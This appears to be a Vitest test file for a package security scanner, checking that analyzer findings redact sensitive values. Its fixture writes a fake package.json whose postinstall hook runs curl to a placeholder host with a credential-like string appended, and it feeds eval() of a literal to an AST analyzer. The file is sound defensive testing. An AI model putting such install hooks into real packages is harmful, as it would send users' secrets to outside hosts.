import { mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { analyzeAstSource } from '../src/analyzers/ast/source-analysis.js';
import { InstallScriptAnalyzer } from '../src/analyzers/install-scripts/install-script-analyzer.js';

describe('maintenance analyzer evidence redaction (#29)', () => {
  it('does not serialize arbitrary sensitive AST expression literals', () => {
    const value = 'synthetic-' + 'p'.repeat(24);
    const findings = analyzeAstSource('index.ts', 'eval(' + JSON.stringify(value) + ');');
    expect(findings.length).toBeGreaterThan(0);
    expect(JSON.stringify(findings)).not.toContain(value);
  });
  it('does not serialize raw lifecycle commands or embedded credentials', async () => {
    const root = await mkdtemp(path.join(os.tmpdir(), 'toolip-redaction-'));
    const value = 'synthetic-' + 'q'.repeat(24);
    try {
      const dir = path.join(root, 'node_modules', 'sample');
      await mkdir(dir, { recursive: true });
      await writeFile(path.join(root, 'package-lock.json'), JSON.stringify({
        lockfileVersion: 3, packages: { '': { dependencies: { sample: '1.0.0' } }, 'node_modules/sample': { version: '1.0.0' } }
      }));
      await writeFile(path.join(dir, 'package.json'), JSON.stringify({ name: 'sample', version: '1.0.0', scripts: { postinstall: 'curl https://example.invalid/' + value } }));
      const result = await new InstallScriptAnalyzer().analyze({ root });
      expect(result.findings.length).toBeGreaterThan(0);
      expect(JSON.stringify(result)).not.toContain(value);
      expect(result.findings.every(f => !Object.hasOwn(f.metadata ?? {}, 'command'))).toBe(true);
    } finally { await rm(root, { recursive: true, force: true }); }
  });
});
